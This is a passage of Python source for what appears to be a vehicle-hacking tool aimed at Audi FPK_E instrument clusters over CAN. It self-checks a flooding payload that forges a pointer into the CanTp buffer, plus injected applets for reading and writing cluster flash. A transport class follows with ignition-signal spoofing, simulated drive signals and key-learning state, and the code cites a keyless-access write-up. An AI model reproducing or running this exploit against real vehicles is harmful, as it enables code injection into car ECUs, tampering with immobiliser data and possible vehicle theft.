    if FPKE_POINTER_FRAME != 1019 or FPKE_BLOCK_BUFFER + 8 * FPKE_POINTER_FRAME != FPKE_CANTP_CH9_PTR:
        raise RuntimeError("FPK_E CanTp channel-9 pointer frame calculation mismatch")
    if FPKE_1703_POINTER_FRAME != 964 or FPKE_1703_BLOCK_BUFFER + 8 * FPKE_1703_POINTER_FRAME != FPKE_1703_CANTP_PTR:
        raise RuntimeError("FPK_E 1703 CanTp channel-3 pointer frame calculation mismatch")
    if flood_payload(FPKE_POINTER_FRAME) != bytes.fromhex("0d31dffe00000000"):
        raise RuntimeError("FPK_E frame 1019 forged pointer bytes mismatch")
    if flood_payload(FPKE_1703_POINTER_FRAME, profile="1703") != bytes.fromhex("195adffee55adffe"):
        raise RuntimeError("FPK_E 1703 frame 964 forged pointer bytes mismatch")
    if len(FPKE_BFLASH_BUF_PAYLOAD) != 234 or hashlib.sha256(FPKE_BFLASH_BUF_PAYLOAD).hexdigest() != FPKE_BFLASH_BUF_PAYLOAD_SHA256:
        raise RuntimeError("FPK_E BFlash buffer applet SHA-256 mismatch")
    if len(FPKE_UFLASH_BUF_PAYLOAD) != 132 or hashlib.sha256(FPKE_UFLASH_BUF_PAYLOAD).hexdigest() != FPKE_UFLASH_BUF_PAYLOAD_SHA256:
        raise RuntimeError("FPK_E UFlash buffer applet SHA-256 mismatch")
    for prof_name, prof in FPKE_PROFILES.items():
        tpl = prof["template"]
        if len(tpl) != 0x2000 or hashlib.sha256(tpl).hexdigest() != prof["template_sha256"]:
            raise RuntimeError(f"FPK_E {prof_name} template length or SHA-256 mismatch")
        ptr_frame = int(prof["pointer_frame"])
        ptr_off = int(prof.get("pointer_offset", 0))
        if int(prof["block_buffer"]) + 8 * ptr_frame + ptr_off != int(prof["cantp_ptr"]):
            raise RuntimeError(f"FPK_E {prof_name} CanTp pointer frame calculation mismatch")
        if int(prof["forged_ptr"]) + 6 != int(prof["level_address"]):
            raise RuntimeError(f"FPK_E {prof_name} forged_ptr / level_address offset mismatch")
        fp_frame = flood_payload(ptr_frame, profile=prof_name)
        if fp_frame[ptr_off : ptr_off + 4] != int(prof["forged_ptr"]).to_bytes(4, "little"):
            raise RuntimeError(f"FPK_E {prof_name} forged pointer frame payload mismatch")
        bf_app = build_fpke_bflash_buf_applet(prof_name)
        if not (64 <= len(bf_app) <= 256) or not bf_app.startswith(bytes.fromhex("e59740009236a000e62f2000")):
            raise RuntimeError(f"Invalid BFlash buffer applet for {prof_name}: len={len(bf_app)}")
        uf_app = build_fpke_uflash_buf_applet(prof_name)
        if not (64 <= len(uf_app) <= 256):
            raise RuntimeError(f"Invalid UFlash buffer applet size for {prof_name}: {len(uf_app)}")
        for mode in ("direct", "bflash", "uflash"):
            stream_app = build_fpke_can_stream_applet(mode, profile=prof_name)
            if not (64 <= len(stream_app) <= 256):
                raise RuntimeError(f"Invalid stream applet size for {prof_name}/{mode}: {len(stream_app)}")
        for app_name, app_blob, max_sz in (
            (
                "dflash_bc",
                build_fpke_dflash_bc_applet(
                    applet_entry=prof["applet_entry"],
                    caller_return=prof["caller_return"],
                    caller_r29=prof["caller_r29"],
                ),
                256,
            ),
            (
                "dflash_write",
                build_fpke_dflash_write_applet(
                    applet_entry=prof["applet_entry"],
                    caller_return=prof["caller_return"],
                ),
                256,
            ),
            ("swresa_reset", build_fpke_swresa_reset_applet(), 64),
        ):
            if not (16 <= len(app_blob) <= max_sz):
                raise RuntimeError(f"Invalid {prof_name}/{app_name} applet size: {len(app_blob)} (max {max_sz})")
    chunks = partition_chunks(FPKE_DFLASH_SIZE, 500)
    if len(chunks) != 132 or sum(chunks) != FPKE_DFLASH_SIZE or chunks[-1] != 36:
        raise RuntimeError("FPK_E DFlash partition check failed")
    # NIST SP 800-38A AES-128-CBC vector
    key = bytes.fromhex("2b7e151628aed2a6abf7158809cf4f3c")
    iv = bytes.fromhex("000102030405060708090a0b0c0d0e0f")
    plain = bytes.fromhex("6bc1bee22e409f96e93d7e117393172aae2d8a571e03ac9c9eb76fac45af8e51")
    expected = bytes.fromhex("7649abac8119b246cee98e9b12e9197d5086cb9b507219ee95db113a917678b2")
    if aes128_cbc_encrypt(key, iv, plain) != expected:
        raise RuntimeError("FPK_E AES-128-CBC self-test failed")


def atomic_write(path: Path, data: bytes) -> None:
    """Atomically write `data` to `path` via a sibling temporary file."""
    path = Path(path)
    path.parent.mkdir(parents=True, exist_ok=True)
    tmp_path: Path | None = None
    try:
        with tempfile.NamedTemporaryFile(dir=path.parent, prefix=path.name + ".", delete=False) as fh:
            tmp_path = Path(fh.name)
            fh.write(data)
        tmp_path.replace(path)
    finally:
        if tmp_path is not None and tmp_path.exists():
            with contextlib.suppress(OSError):
                tmp_path.unlink()


# ────────────────────────────── FPK_E CAN Transport Link ──────────────────────────────


class FpkeCanLink:
    """High-throughput CAN link for VAG FPK_E (11-bit UDS `0x714/0x77E`, 29-bit Continental `0x1BFCA2xx`, raw `0x6F1`).

    Uses the same tuned `python-can` + `_tune_slcan_bus` (256 KB RX buffer, bulk `in_waiting` reads, 1 ms Win32 timer,
    and ISO-TP `FlowControl` handling) as `J533CanLink`. Only native CAN interfaces (`slcan`, `gs_usb`, etc.) are
    permitted; D-PDU / J2534 wrappers are explicitly rejected.
    """

    UDS_TX_ID = FPKE_UDS_TX_ID
    UDS_RX_ID = FPKE_UDS_RX_ID
    STREAM_RX_ID = FPKE_STREAM_RX_ID

    def __init__(
        self,
        port: str,
        *,
        interface: str = "slcan",
        bitrate: int = 500_000,
        tty_baudrate: int = 115_200,
        log_path: Path | None = None,
        bus: Any | None = None,
        sw_profile: str | None = None,
        via_gateway: bool = False,
        ecu_kind: str = "fpke",
    ) -> None:
        if bus is None and not via_gateway and ecu_kind != "kombi" and interface not in FPKE_NATIVE_INTERFACES:
            raise RuntimeError(
                tr("can.fpke.direct_fpk_e_bench_operations_without_j533", interface=interface)
            )
        self.port = port
        self.interface = interface
        self.via_gateway = bool(via_gateway)
        self.ecu_kind = str(ecu_kind or "fpke")
        self._sw_profile: str | None = None
        self._resolved_saved_return: tuple[str, int] | None = None
        self.sw_profile = sw_profile.strip().lower() if sw_profile else None
        self._explicit_sw_profile: str | None = self.sw_profile
        self._fallback_sw_profile: str | None = None
        self._stack_profile_verified: bool = False
        self._pre_recovery_dflash_raw: bytes | None = None
        self.is_closed = False
        self.level8_active = False
        self.tx_frames = 0
        self.rx_frames = 0
        self._t0 = time.monotonic()
        self._tx_lock = threading.Lock()
        self._kl15_lock = threading.Lock()
        self._kl15_cnt = 0
        self._history_lock = threading.Lock()
        self._log_lock = threading.Lock()
        self._history: list[tuple[float, str, int, bool, bytes]] = []
        self._rx_trace_suspended = 0
        self._log_file = None
        self._borrowed: Any = None
        self.bus: Any = None
        self._owns_bus = False
        self._timer_held = False
        self._hw_uds = False
        self._keepalive_stop: threading.Event | None = None
        self._keepalive_thread: threading.Thread | None = None
        self._keepalive_started_at: float | None = None
        self._drive_stop: threading.Event | None = None
        self._drive_thread: threading.Thread | None = None
        self.sim_speed_kmh: float = 0.0
        self.sim_rpm: float = 800.0
        self.sim_temp_c: float = 90.0
        self.sim_auto_sweep: bool = True
        self._saved_coil_key_flags: tuple[int | None, int] | None = None
        self._active_coil_learn_mode: int | None = None
        self._active_coil_kc: bytes | None = None
        self._coil_progress: CoilProgress | None = None
        self._coil_attempt_uncertain = False
        self._bus_broken: bool = False
        # Set behind a J533 bridge driven by a slow adapter: sends the level-8 stream from the gateway itself, which
        # holds the stream built for `gateway_burst_profile`
        self.gateway_burst: Any = None
        self.gateway_burst_profile: str | None = None

        if bus is None:
            close_active_fpke_link()

        try:
            self.attach_log(log_path)

            if bus is not None:
                self.bus = bus
                self._owns_bus = False
            elif interface == "dpdu":
                from contitool.can import dpdu

                self._borrowed = dpdu.open_session(port or "", bitrate)
                self.bus = self._borrowed
                self._owns_bus = False
            elif interface == "j2534":
                from contitool.can.j2534 import J2534Bus

                self.bus = J2534Bus(port, bitrate)
                self._owns_bus = True
            elif interface == "canhacker":
                from contitool.can.canhacker import CanHackerBus

                self.bus = CanHackerBus(port or "", bitrate)
                self._owns_bus = True
            else:
                kwargs: dict[str, Any] = {
                    "interface": interface,
                    "channel": port,
                    "bitrate": bitrate,
                    "timeout": 0.1,
                }
                if interface == "slcan":
                    kwargs["tty_baudrate"] = tty_baudrate
                from contitool.can.transport import _validate_and_open_can_bus

                self.bus = _validate_and_open_can_bus(kwargs)
                self._owns_bus = True
                if interface == "slcan":
                    _tune_slcan_bus(self.bus)
            self._timer_held = _acquire_win_timer()
            self._attached_bus_trace = False
            self._link_open_logged = False
            if (
                bus is not None
                and _session_log.active_session() is not None
                and not getattr(self.bus, "_contitool_native_trace", False)
                and not getattr(self.bus, "_contitool_session_traced", False)
            ):
                _session_log.attach_bus_trace(
                    self.bus,
                    f"{interface or 'bus'}:{port or 'injected'}",
                    emit_open=False,
                )
                self._attached_bus_trace = bool(getattr(self.bus, "_contitool_session_traced", False))
            self._link_open_logged = True
            _session_log.record_bus_event(
                "link_open",
                bus=getattr(self.bus, "_trace_tag", f"{interface}:{port}"),
                extra={
                    "link": type(self).__name__,
                    "ecu_kind": self.ecu_kind,
                    "via_gateway": self.via_gateway,
                    "tx_id": f"0x{self.UDS_TX_ID:03X}",
                    "rx_id": f"0x{self.UDS_RX_ID:03X}",
                },
            )
        except BaseException:
            self.close()
            raise

    @property
    def sw_profile(self) -> str | None:
        return self._sw_profile

    @sw_profile.setter
    def sw_profile(self, value: str | None) -> None:
        norm = value.strip().lower() if isinstance(value, str) and value.strip() else None
        if self._sw_profile != norm:
            self._resolved_saved_return = None
        self._sw_profile = norm

    def attach_log(self, log_path: Path | None) -> None:
        with self._log_lock:
            if self._log_file is not None:
                with contextlib.suppress(Exception):
                    self._log_file.close()
                self._log_file = None
            if log_path is not None:
                log_path.parent.mkdir(parents=True, exist_ok=True)
                self._log_file = log_path.open("a", encoding="utf-8", buffering=1)

    def close(self) -> None:
        self.is_closed = True
        self.level8_active = False
        self._stack_profile_verified = False
        self._pre_recovery_dflash_raw = None
        self._resolved_saved_return = None
        self._saved_coil_key_flags = None
        self._active_coil_learn_mode = None
        self._active_coil_kc = None
        self._coil_progress = None
        self._coil_attempt_uncertain = False
        self.stop_drive_simulation()
        self.stop_keepalive()
        if getattr(self, "_link_open_logged", False) and not getattr(self, "_link_close_logged", False):
            self._link_close_logged = True
            _session_log.record_bus_event(
                "link_close",
                bus=getattr(getattr(self, "bus", None), "_trace_tag", f"{getattr(self, 'interface', '')}:{getattr(self, 'port', '')}"),
                extra={
                    "link": type(self).__name__,
                    "ecu_kind": getattr(self, "ecu_kind", ""),
                    "tx_frames": getattr(self, "tx_frames", 0),
                    "rx_frames": getattr(self, "rx_frames", 0),
                },
            )
        if getattr(self, "_attached_bus_trace", False) and getattr(self, "bus", None) is not None:
            _session_log.detach_bus_trace(self.bus)
            self._attached_bus_trace = False
        if getattr(self, "_timer_held", False):
            _release_win_timer()
            self._timer_held = False
        if getattr(self, "_owns_bus", False) and getattr(self, "bus", None) is not None:
            with contextlib.suppress(Exception):
                shutdown_owned_bus(self.bus, self.interface)
            self._owns_bus = False
        if getattr(self, "_borrowed", None) is not None:
            from contitool.can import dpdu

            dpdu.release_session(self._borrowed)
            self._borrowed = None
        with self._log_lock:
            if self._log_file is not None:
                with contextlib.suppress(Exception):
                    self._log_file.close()
                self._log_file = None

    def __enter__(self) -> FpkeCanLink:
        return self

    def __exit__(self, exc_type: Any, exc: Any, tb: Any) -> None:
        annotate_can_failure(exc, self)
        self.close()

    def _record_frame(self, direction: str, arb_id: int, extended: bool, data: bytes) -> None:
        rel_t = time.monotonic() - self._t0
        if not (direction == "rx" and self._rx_trace_suspended):
            with self._history_lock:
                self._history.append((rel_t, direction, arb_id, extended, data))
            with self._log_lock:
                if self._log_file is not None:
                    self._log_file.write(
                        json.dumps(
                            {
                                "time": time.time(),
                                "direction": direction,
                                "id": f"0x{arb_id:08X}" if extended else f"0x{arb_id:03X}",
                                "extended": extended,
                                "dlc": len(data),
                                "data": data.hex(),
                            }
                        )
                        + "\n"
                    )

    def _write_uds_jsonl(self, direction: str, arb_id: int, data: bytes, *, error: str = "") -> None:
        """Write bounded hardware ISO-TP UDS trace lines directly to per-op `can.jsonl` without polluting `.can.log`."""
        with self._log_lock:
            if self._log_file is not None:
                rec: dict[str, Any] = {
                    "time": time.time(),
                    "direction": direction,
                    "id": f"0x{arb_id:03X}",
                    "extended": False,
                    "dlc": len(data),
                    "data": data[:16].hex(),
                }
                if error:
                    rec["error"] = error
                self._log_file.write(json.dumps(rec) + "\n")

    @contextlib.contextmanager
    def suspend_rx_trace(self) -> Iterator[None]:
        bus_tag = getattr(
            getattr(self, "bus", None),
            "_trace_tag",
            f"{getattr(self, 'interface', '')}:{getattr(self, 'port', '')}",
        )
        self._rx_trace_suspended += 1
        _session_log.push_can_trace_suspend(reason="rx_stream", bus=bus_tag)
        try:
            yield
        finally:
            self._rx_trace_suspended -= 1
            _session_log.pop_can_trace_suspend(bus=bus_tag)

    def write_stream_summary(self, address: int, expected: int, received: int, frames: int) -> None:
        _session_log.record_bus_event(
            "rx_stream_summary",
            bus=getattr(
                getattr(self, "bus", None),
                "_trace_tag",
                f"{getattr(self, 'interface', '')}:{getattr(self, 'port', '')}",
            ),
            extra={
                "id": f"0x{self.STREAM_RX_ID:03X}",
                "address": f"0x{address:08X}",
                "expected_bytes": expected,
                "received_bytes": received,
                "frames": frames,
            },
        )
        with self._log_lock:
            if self._log_file is not None:
                self._log_file.write(
                    json.dumps(
                        {
                            "time": time.time(),
                            "direction": "rx_stream",
                            "id": f"0x{self.STREAM_RX_ID:03X}",
                            "address": f"0x{address:08X}",
                            "expected_bytes": expected,
                            "received_bytes": received,
                            "frames": frames,
                        }
                    )
                    + "\n"
                )

    def save_can_log(self, path: Path) -> None:
        """Save TX/RX frame history in the `audi-83a-keyless-can-access.md` `.can.log` text format."""
        with self._history_lock:
            history = list(self._history)
        lines = [
            f"{ts:.6f} {direction} {can_id:08X} {int(extended)} {len(data)} {data.hex()}"
            for ts, direction, can_id, extended, data in history
        ]
        atomic_write(path, ("\n".join(lines) + ("\n" if lines else "")).encode("utf-8"))

    # ── Keepalive background thread (0x3C0, 0x663, 0x585, 0x3BE) & bench controls ──

    def is_keepalive_running(self) -> bool:
        return self._keepalive_thread is not None and self._keepalive_thread.is_alive()

    def send_kl15_frame(self, *, kl15: bool = True) -> None:
        """Send one `0x3C0 Klemmen_Status_01` frame with valid `CRC8H2F` and a shared rolling counter."""
        with self._kl15_lock:
            cnt = self._kl15_cnt
            self._kl15_cnt = (cnt + 1) & 0x0F
        self.send_frame(0x3C0, build_fpke_drive_frame(0x3C0, cnt, kl15=kl15), extended=False)

    def start_keepalive(self) -> None:
        if self.via_gateway or self.is_keepalive_running():
            return
        stop = threading.Event()
        self._keepalive_stop = stop
        if self._keepalive_started_at is None:
            self._keepalive_started_at = time.monotonic()

        def _loop() -> None:
            tick = 0
            raw_bus_ka = getattr(self.bus, "_bus", None) or self.bus
            ka_gap = 0.012 if getattr(raw_bus_ka, "serialPortOrig", None) is not None else 0.002
            ka_cycle_wait = 0.15 if ka_gap > 0.005 else 0.19
            while not stop.is_set():
                if getattr(self.bus, "spent", False):
                    break
                if self._hw_uds:
                    if stop.wait(0.05):
                        break
                    continue
                if tick % 2 == 0:
                    with contextlib.suppress(Exception):
                        self.send_frame(FPKE_NM_WAKE_ID, FPKE_NM_WAKE_DATA, extended=True)
                    if stop.wait(ka_gap):
                        break
                for can_id, payload in FPKE_KEEPALIVE_PATTERN:
                    if stop.is_set() or getattr(self.bus, "spent", False):
                        break
                    if self.is_drive_simulation_running() and can_id in (0x3C0, 0x3BE):
                        continue
                    with contextlib.suppress(Exception):
                        if can_id == 0x3C0:
                            self.send_kl15_frame(kl15=True)
                        else:
                            self.send_frame(can_id, payload, extended=False)
                    if stop.wait(ka_gap):
                        break
                tick += 1
                stop.wait(ka_cycle_wait)

        t = threading.Thread(target=_loop, name="fpke-keepalive", daemon=True)
        self._keepalive_thread = t
        t.start()

    def stop_keepalive(self) -> None:
        if self._keepalive_stop is not None:
            self._keepalive_stop.set()
        if self._keepalive_thread is not None:
            self._keepalive_thread.join(timeout=1.0)
        self._keepalive_stop = None
        self._keepalive_thread = None
        self._keepalive_started_at = None

    def set_kl15(self, enabled: bool) -> None:
        """Enable or disable periodic KL15 ignition broadcast (`0x3C0` + `0x663` + `0x585` + `0x3BE`)."""
        if self.via_gateway:
            raise RuntimeError(
                tr("can.fpke.bench_komfort_can_kl15_ignition_spoofing_not")
            )
        if enabled:
            self.start_keepalive()
            with contextlib.suppress(Exception):
                self.send_frame(FPKE_NM_WAKE_ID, FPKE_NM_WAKE_DATA, extended=True)
                self.send_kl15_frame(kl15=True)
                self.send_frame(0x663, bytes.fromhex("0000000e00000000"), extended=False)
        else:
            self.stop_drive_simulation()
            self.stop_keepalive()
            for _ in range(3):
                with contextlib.suppress(Exception):
                    self.send_kl15_frame(kl15=False)
                time.sleep(0.02)

    def send_mfl_button(self, code: int, event: int = 1, hold_s: float = 0.2) -> None:
        """Send a steering-wheel button press on `0x5BF` (`MFL_Tasten_Kon_01`) with `0x663` group-5 master supervision."""
        self.send_frame(0x663, bytes.fromhex("0000000e00000000"), extended=False)
        self.send_frame(0x5BF, bytes([code & 0xFF, 0x00, event & 0xFF, 0x00]), extended=False)
        if hold_s > 0:
            time.sleep(hold_s)
        self.send_frame(0x5BF, b"\x00\x00\x00\x00", extended=False)

    def is_drive_simulation_running(self) -> bool:
        return self._drive_thread is not None and self._drive_thread.is_alive()

    def set_drive_targets(
        self,
        *,
        speed_kmh: float | None = None,
        rpm: float | None = None,
        temp_c: float | None = None,
        auto_sweep: bool | None = None,
    ) -> None:
        if speed_kmh is not None:
            self.sim_speed_kmh = max(0.0, min(260.0, float(speed_kmh)))
        if rpm is not None:
            self.sim_rpm = max(0.0, min(7000.0, float(rpm)))
        if temp_c is not None:
            self.sim_temp_c = max(0.0, min(130.0, float(temp_c)))
        if auto_sweep is not None:
            self.sim_auto_sweep = bool(auto_sweep)

    def start_drive_simulation(self, *, auto_sweep: bool | None = None) -> None:
        """Start background gauge signal generator (`0x31B`, `0x107`, `0x640`, `0x647`, `0x040`) with E2E CRC8H2F."""
        if self.via_gateway:
            raise RuntimeError(
                tr("can.fpke.bench_komfort_can_drive_gauge_simulation_not")
            )
        if auto_sweep is not None:
            self.sim_auto_sweep = bool(auto_sweep)
        if self.is_drive_simulation_running():
            return
        self.start_keepalive()
        stop = threading.Event()
        self._drive_stop = stop

        def _drive_loop() -> None:
            t0 = time.monotonic()
            tick = 0
            dist_m = 0.0
            prev_t = t0
            cnt: dict[int, int] = {cid: 0 for cid in (0x3C0, 0x31B, 0x0FD, 0x107, 0x3BE, 0x640, 0x647, 0x040, 0x65D)}
            while not stop.is_set():
                now = time.monotonic()
                dt = max(0.0, now - prev_t)
                prev_t = now
                if self.sim_auto_sweep:
                    phase = (now - t0) % 16.0
                    if phase < 6.0:
                        frac = phase / 6.0
                        spd = 120.0 * frac
                        rpm = 800.0 + 2700.0 * frac
                    elif phase < 10.0:
                        spd = 120.0
                        rpm = 3500.0
                    else:
                        frac = max(0.0, 1.0 - (phase - 10.0) / 6.0)
                        spd = 120.0 * frac
                        rpm = 800.0 + 2700.0 * frac
                    self.sim_speed_kmh = spd
                    self.sim_rpm = rpm
                else:
                    spd = self.sim_speed_kmh
                    rpm = self.sim_rpm
                dist_m += (spd / 3.6) * dt

                # 20 ms grid: 0x0FD & 0x107 every 20 ms; 0x31B & 0x040 every 40 ms; 0x3C0/0x3BE/0x640/0x647/0x65D every 100 ms
                due = [0x0FD, 0x107]
                if tick % 2 == 0:
                    due.extend([0x31B, 0x040])
                if tick % 5 == 0:
                    due.extend([0x3C0, 0x3BE, 0x640, 0x647, 0x65D])
                for cid in due:
                    if stop.is_set():
                        break
                    c = cnt[cid]
                    cnt[cid] = (c + 1) & 0x0F
                    frame = build_fpke_drive_frame(
                        cid,
                        c,
                        speed_kmh=spd,
                        rpm=rpm,
                        temp_c=self.sim_temp_c,
                        distance_m=dist_m,
                        kl15=True,
                    )
                    with contextlib.suppress(Exception):
                        self.send_frame(cid, frame, extended=False)
                tick += 1
                stop.wait(0.02)

        t = threading.Thread(target=_drive_loop, name="fpke-drive-sim", daemon=True)
        self._drive_thread = t
        t.start()

    def stop_drive_simulation(self) -> None:
        if self._drive_stop is not None:
            self._drive_stop.set()
        if self._drive_thread is not None:
            self._drive_thread.join(timeout=1.0)
        self._drive_stop = None
        self._drive_thread = None

    @contextlib.contextmanager
    def paused_keepalive(self) -> Iterator[None]:
        """Temporarily pause keepalive and drive simulation during time-critical bursts (`0x1BFCA2ED` or `0x6F1` streaming)."""
        was_ka = self.is_keepalive_running()
        was_drv = self.is_drive_simulation_running()
        if was_drv:
            self.stop_drive_simulation()
        if was_ka:
            self.stop_keepalive()
        try:
            yield
        finally:
            if was_ka:
                self.start_keepalive()
            if was_drv:
                self.start_drive_simulation()

    # ── Frame & ISO-TP I/O ──

    def drain_rx(self, max_frames: int = 128, *, quick: bool = False) -> int:
        slcan_port = getattr(self.bus, "serialPortOrig", None)
        port = slcan_port if quick else None
        parsed = getattr(self.bus, "_queue", None)
        raw_buf = getattr(self.bus, "_buffer", None)
        drained = 0
        polls = 0
        max_polls = max_frames * 4 + 128
        while drained < max_frames and polls < max_polls:
            polls += 1
            has_buf_line = isinstance(raw_buf, bytearray) and (13 in raw_buf or 7 in raw_buf)
            if (
                port is not None
                and callable(getattr(port, "in_waiting", None)) is False
                and not getattr(port, "in_waiting", 0)
                and not (parsed and parsed.qsize())
                and not has_buf_line
            ):
                break
            msg = self.bus.recv(timeout=0.0)
            if msg is None:
                still_queued = (
                    (isinstance(raw_buf, bytearray) and (13 in raw_buf or 7 in raw_buf))
                    or bool(parsed and parsed.qsize())
                    or bool(slcan_port is not None and getattr(slcan_port, "in_waiting", 0))
                )
                if still_queued:
                    continue
                break
            raw = bytes(msg.data)
            self.rx_frames += 1
            drained += 1
            if drained <= 32:
                self._record_frame("rx", msg.arbitration_id, bool(msg.is_extended_id), raw)
        return drained

    def drain_until_quiet(
        self,
        identifier: int | None = None,
        *,
        quiet_window: float = 0.03,
        max_wait: float = 0.4,
    ) -> int:
        """Drain frames until `identifier` (or the whole bus) stays silent for `quiet_window` seconds."""
        deadline = time.monotonic() + max_wait
        quiet_since = time.monotonic()
        discarded = 0
        while time.monotonic() < deadline:
            rem_quiet = quiet_window - (time.monotonic() - quiet_since)
            if rem_quiet <= 0:
                break
            wait = min(0.015, max(0.002, rem_quiet), max(0.001, deadline - time.monotonic()))
            msg = self.bus.recv(timeout=wait)
            if msg is None:
                continue
            raw = bytes(msg.data)
            is_ext = bool(msg.is_extended_id)
            self.rx_frames += 1
            if discarded < 32:
                self._record_frame("rx", msg.arbitration_id, is_ext, raw)
            if identifier is None or msg.arbitration_id == identifier:
                discarded += 1
                quiet_since = time.monotonic()
        return discarded

    def send_frame(
        self,
        identifier: int,
        data: bytes | bytearray,
        *,
        extended: bool = False,
        pad: int | None = None,
    ) -> None:
        raw = bytes(data)
        if pad is not None and len(raw) < 8:
            raw += bytes([pad]) * (8 - len(raw))
        msg = can.Message(arbitration_id=identifier, data=raw, is_extended_id=extended)
        with self._tx_lock:
            self.bus.send(msg, timeout=FRAME_SEND_TIMEOUT)
            self.tx_frames += 1
        self._record_frame("tx", identifier, extended, raw)

    def receive_frame(
        self,
        identifier: int | None = None,
        *,
        extended: bool | None = None,
        timeout: float = 2.0,
    ) -> Any:
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            wait = min(0.05, max(0.002, deadline - time.monotonic()))
            msg = self.bus.recv(timeout=wait)
            if msg is None:
                continue
            raw = bytes(msg.data)
            is_ext = bool(msg.is_extended_id)
            self.rx_frames += 1
            self._record_frame("rx", msg.arbitration_id, is_ext, raw)
            if identifier is not None and not is_data_reply(msg, identifier):
                continue
            if extended is not None and is_ext != extended:
                continue
            return msg
        target = f"0x{identifier:X}" if identifier is not None else "any ID"
        raise TimeoutError(f"No CAN frame from {target} within {timeout:.1f}s")

    def receive_flow_control(self, timeout: float = 2.0) -> tuple[int, int]:
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            msg = self.receive_frame(self.UDS_RX_ID, extended=False, timeout=max(0.05, deadline - time.monotonic()))
            fc = parse_flow_control(msg.data, self.UDS_RX_ID)
            if fc is not None:
                return fc
        raise TimeoutError(f"Timed out waiting for ISO-TP FlowControl from 0x{self.UDS_RX_ID:03X}")

    @staticmethod
    def _st_min_seconds(st_min: int) -> float:
        if 0x01 <= st_min <= 0x7F:
            return st_min / 1000.0
        if 0xF1 <= st_min <= 0xF9:
            return (st_min - 0xF0) / 10_000.0
        return 0.0

    def send_uds(self, uds_payload: bytes) -> None:
        """Send 11-bit UDS payload on `0x714` using SingleFrame or MultiFrame with `FlowControl` from `0x77E`."""
        payload = bytes(uds_payload)
        if not payload:
            raise ValueError("Empty UDS payload")
        length = len(payload)
        if length > 4095:
            raise ValueError(tr("can.transport.payload_too_large", length=length))
        if length <= 7:
            self.send_frame(self.UDS_TX_ID, bytes([length]) + payload, extended=False, pad=0xAA)
            return
        self.send_frame(
            self.UDS_TX_ID,
            bytes([0x10 | ((length >> 8) & 0x0F), length & 0xFF]) + payload[:6],
            extended=False,
        )
        block_size, st_min = self.receive_flow_control()
        seq = 1
        offset = 6
        sent = 0
        delay = self._st_min_seconds(st_min)
        while offset < length:
            if delay == 0 and hasattr(self.bus, "send_batch"):
                limit = block_size or ((length - offset + 6) // 7)
                batch: list[Any] = []
                while offset < length and len(batch) < limit:
                    chunk = payload[offset : offset + 7]
                    raw = bytes([0x20 | seq]) + chunk
                    if len(raw) < 8:
                        raw += b"\xaa" * (8 - len(raw))
                    msg = can.Message(arbitration_id=self.UDS_TX_ID, data=raw, is_extended_id=False)
                    self._record_frame("tx", self.UDS_TX_ID, False, raw)
                    batch.append(msg)
                    seq = (seq + 1) & 0x0F
                    offset += len(chunk)
                    sent += 1
                with self._tx_lock:
                    self.bus.send_batch(batch, timeout=BLOCK_SEND_TIMEOUT)
                    self.tx_frames += len(batch)
            else:
                chunk = payload[offset : offset + 7]
                self.send_frame(self.UDS_TX_ID, bytes([0x20 | seq]) + chunk, extended=False, pad=0xAA)
                seq = (seq + 1) & 0x0F
                offset += len(chunk)
                sent += 1
                if delay > 0 and offset < length:
                    time.sleep(delay)
            if block_size and sent == block_size and offset < length:
                block_size, st_min = self.receive_flow_control()
                sent = 0
                delay = self._st_min_seconds(st_min)

    def receive_uds(self, timeout: float = 2.0) -> bytes:
        """Receive 11-bit UDS response on `0x77E` with strict sequence number and length validation."""
        deadline = time.monotonic() + timeout
        while True:
            rem = deadline - time.monotonic()
            if rem <= 0:
                raise TimeoutError(f"UDS response timeout ({timeout:.1f}s) on 0x{self.UDS_RX_ID:03X}")
            first = self.receive_frame(self.UDS_RX_ID, extended=False, timeout=rem)
            raw0 = bytes(first.data)
            if not raw0:
                continue
            kind = raw0[0] >> 4
            if kind == 0:
                sf_len = isotp_response_length(raw0, self.UDS_RX_ID)
                return raw0[1 : 1 + sf_len]
            if kind == 1:
                total = isotp_response_length(raw0, self.UDS_RX_ID)
                output = bytearray(raw0[2:])
                seq = 1
                raw_bus = getattr(self.bus, "_bus", None) or self.bus
                is_slcan = getattr(raw_bus, "serialPortOrig", None) is not None
                st_min = 0x04 if (is_slcan and total > 192) else (0x01 if (is_slcan and total > 48) else 0x00)
                self.send_frame(self.UDS_TX_ID, bytes([0x30, 0x00, st_min]), extended=False, pad=0xAA)
                try:
                    while len(output) < total:
                        rem_cf = deadline - time.monotonic()
                        if rem_cf <= 0:
                            raise TimeoutError(
                                f"ISO-TP ConsecutiveFrame timeout on 0x{self.UDS_RX_ID:03X} ({len(output)}/{total} B)"
                            )
                        try:
                            msg = self.receive_frame(self.UDS_RX_ID, extended=False, timeout=min(rem_cf, 0.85))
                        except TimeoutError as cf_exc:
                            raise TimeoutError(
                                f"ISO-TP ConsecutiveFrame timeout on 0x{self.UDS_RX_ID:03X} ({len(output)}/{total} B)"
                            ) from cf_exc
                        cf = bytes(msg.data)
                        validate_consecutive_frame(cf, total - len(output), self.UDS_RX_ID)
                        if (cf[0] & 0x0F) != (seq & 0x0F):
                            raise RuntimeError(
                                f"ISO-TP sequence error on 0x{self.UDS_RX_ID:03X}: expected {seq & 0x0F:X}, got {cf.hex()}"
                            )
                        output.extend(cf[1:])
                        seq += 1
                except Exception:
                    # Let the cluster finish sending any remaining ConsecutiveFrames so AUTOSAR Dcm releases its
                    # half-duplex TX lock before the caller sends a retry FirstFrame (#rc37 Kombi slcan burst fix).
                    with contextlib.suppress(Exception):
                        self.drain_until_quiet(self.UDS_RX_ID, quiet_window=0.03, max_wait=0.35)
                    raise
                return bytes(output[:total])

    @contextlib.contextmanager
    def uds_session(self) -> Iterator[bool]:
        """Use hardware ISO-TP (D-PDU ISO_15765 / J2534 ISO15765) when routing UDS through a gateway."""
        if self._hw_uds:
            yield True
            return
        bus_ctx = getattr(self.bus, "uds_session", None)
        if not (self.via_gateway or self.ecu_kind == "kombi") or not callable(bus_ctx):
            yield False
            return
        pause_ctx = (
            self.paused_keepalive()
            if (not self.via_gateway and (self.is_keepalive_running() or self.is_drive_simulation_running()))
            else contextlib.nullcontext()
        )
        with pause_ctx, bus_ctx(self.UDS_TX_ID, self.UDS_RX_ID) as active:
            self._hw_uds = bool(active)
            try:
                yield self._hw_uds
            finally:
                self._hw_uds = False

    def _needs_hw_uds(self) -> bool:
        if self._hw_uds:
            return True
